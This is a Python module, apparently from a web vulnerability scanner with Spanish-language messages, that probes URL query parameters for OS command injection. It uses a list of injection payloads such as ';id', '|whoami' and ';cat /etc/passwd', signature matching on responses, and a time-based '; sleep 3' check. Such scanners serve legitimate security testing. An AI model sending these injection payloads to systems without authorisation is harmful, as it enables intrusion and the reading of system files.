import asyncio
import time
import httpx
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

PAYLOADS = [
    (";id",                 "punto y coma Unix"),
    ("|id",                 "pipe Unix"),
    ("$(id)",               "subshell $()"),
    ("`id`",                "backtick"),
    ("&&id",                "AND Unix"),
    ("%0aid",               "newline + id"),
    (";whoami",             "whoami Unix"),
    ("&whoami",             "whoami Windows"),
    ("|whoami",             "pipe whoami"),
    ("|ver",                "ver Windows"),
    ("||dir",               "OR + dir Windows"),
    (";cat /etc/passwd",    "cat passwd"),
    (";ls -la",             "ls directorio"),
]

UNIX_SIGS   = ["uid=", "gid=", "root", "daemon", "nobody", "/bin/", "/usr/", "/home/"]
WIN_SIGS    = ["microsoft windows", "windows ip", "volume in drive", "directory of"]
SLEEP_PAYLOAD = "; sleep 3"
SLEEP_THRESHOLD = 2.5   # segundos


async def run(url: str, timeout: int = 10):
    yield "info", f"Probando inyección de comandos en parámetros de {url}..."
    yield "info", f"Timeout por petición: {timeout}s"

    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    if not params:
        yield "warn", "No se detectaron parámetros GET en la URL."
        yield "info", "Prueba con: https://ejemplo.com/ping?host=google.com"
        return

    yield "info", f"Parámetros encontrados: {list(params.keys())}"
    found = 0

    async with httpx.AsyncClient(timeout=timeout, follow_redirects=True) as client:
        # Baseline
        try:
            t0 = time.monotonic()
            baseline = await client.get(url)
            baseline_time = time.monotonic() - t0
            baseline_len = len(baseline.text)
        except Exception as e:
            yield "error", f"No se pudo obtener baseline: {e}"
            return

        for param in params:
            yield "info", f"--- Probando parámetro: {param} ---"

            # Error-based payloads
            for payload, desc in PAYLOADS:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = test_params[param] + payload

                test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                try:
                    r = await client.get(test_url)
                except Exception:
                    continue

                body = r.text.lower()
                unix_hit = next((s for s in UNIX_SIGS if s in body), None)
                win_hit  = next((s for s in WIN_SIGS  if s in body), None)

                if unix_hit:
                    yield "fail", f"CMD INJECTION [{desc}]: firma Unix '{unix_hit}' en respuesta."
                    found += 1
                elif win_hit:
                    yield "fail", f"CMD INJECTION [{desc}]: firma Windows '{win_hit}' en respuesta."
                    found += 1

            # Time-based: sleep
            yield "info", f"Probando time-based (sleep) en {param}..."
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = test_params[param] + SLEEP_PAYLOAD
            sleep_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                t0 = time.monotonic()
                await client.get(sleep_url)
                elapsed = time.monotonic() - t0
                if elapsed - baseline_time >= SLEEP_THRESHOLD:
                    yield "fail", f"CMD INJECTION time-based: respuesta tardó {elapsed:.1f}s (baseline {baseline_time:.1f}s) con '; sleep 3'."
                    found += 1
                else:
                    yield "info", f"Time-based: {elapsed:.1f}s (sin diferencia significativa con baseline {baseline_time:.1f}s)."
            except Exception:
                pass

    if found == 0:
        yield "pass", "No se detectaron firmas de ejecución de comandos del sistema."
    else:
        yield "fail", f"{found} evidencia(s) de Command Injection detectadas."
